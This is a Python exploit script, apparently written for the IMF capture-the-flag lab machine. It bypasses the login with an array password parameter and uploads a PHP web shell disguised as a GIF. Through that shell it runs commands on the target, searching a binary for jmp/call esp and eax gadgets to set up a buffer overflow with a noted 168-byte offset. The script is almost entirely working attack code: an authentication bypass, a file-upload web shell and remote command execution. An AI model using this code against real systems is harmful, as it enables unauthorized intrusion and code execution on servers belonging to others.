#!/usr/bin/env python3
"""IMF CTF - Buffer overflow exploit for agent binary"""
import requests, re, struct

s = requests.Session()
s.post('http://192.168.1.113/imfadministrator/', data={'user': 'rmichaels', 'pass[]': ''})

gif_header = b'GIF89a\x01\x00\x01\x00\x80\x00\x00\xff\xff\xff\x00\x00\x00!\xf9\x04\x00\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;'
r = s.post('http://192.168.1.113/imfadministrator/uploadr942.php',
    files={'file': ('cmd.gif', gif_header + b'<?=`$_GET[1]`?>', 'image/gif')})
m = re.search(r'<!--\s*([a-f0-9]+)\s*-->', r.text)
shell_url = f'http://192.168.1.113/imfadministrator/uploads/{m.group(1)}.gif'

def cmd(command):
    r = s.get(shell_url, params={'1': command})
    content = r.content
    gif_end = content.find(b'\x00;')
    if gif_end != -1:
        return content[gif_end+2:].decode('utf-8', errors='replace').strip()
    return content[len(gif_header):].decode('utf-8', errors='replace').strip()

# Search for jmp esp (ff e4) and call esp (ff d4) gadgets in the binary
print("=== Finding ROP gadgets ===")
print(cmd("objdump -d /usr/local/bin/agent | grep 'ff e4\\|ff d4'"))

# Also search raw bytes 
print("\n=== Raw search for ff e4 (jmp esp) ===")
print(cmd("xxd /usr/local/bin/agent | grep 'ff e4'"))

print("\n=== Raw search for ff d4 (call esp) ===")
print(cmd("xxd /usr/local/bin/agent | grep 'ff d4'"))

# ROPgadget search
print("\n=== ROPgadget jmp/call esp ===")
print(cmd("ROPgadget --binary /usr/local/bin/agent --only 'jmp|call' | grep esp"))

# If no jmp esp, find other useful gadgets
print("\n=== All jmp/call gadgets ===")
print(cmd("ROPgadget --binary /usr/local/bin/agent --only 'jmp|call' 2>/dev/null | head -20"))

# Also search for 'push esp ; ret' pattern
print("\n=== push esp; ret ===")
print(cmd("ROPgadget --binary /usr/local/bin/agent --ropchain 2>/dev/null | head -10"))

# Check if we can use a known address through nop sled
print("\n=== EIP offset test ===")
# Verify offset: 168 bytes to EIP
# Create a pattern file on the target
result = cmd("python3 -c \"import struct; print(b'A'*168 + b'BBBB' + b'CCCC')\" 2>/dev/null || echo 'python3 not working for bytes'")
print(f"Pattern test: {result}")

# Check for any 'call eax' or 'jmp eax' since report() returns buffer ptr in eax
print("\n=== call/jmp eax gadgets ===")
print(cmd("objdump -d /usr/local/bin/agent | grep 'ff d0\\|ff e0'"))
print(cmd("xxd /usr/local/bin/agent | grep 'ff d0\\|ff e0'"))
print(cmd("ROPgadget --binary /usr/local/bin/agent --only 'jmp|call' | grep eax"))
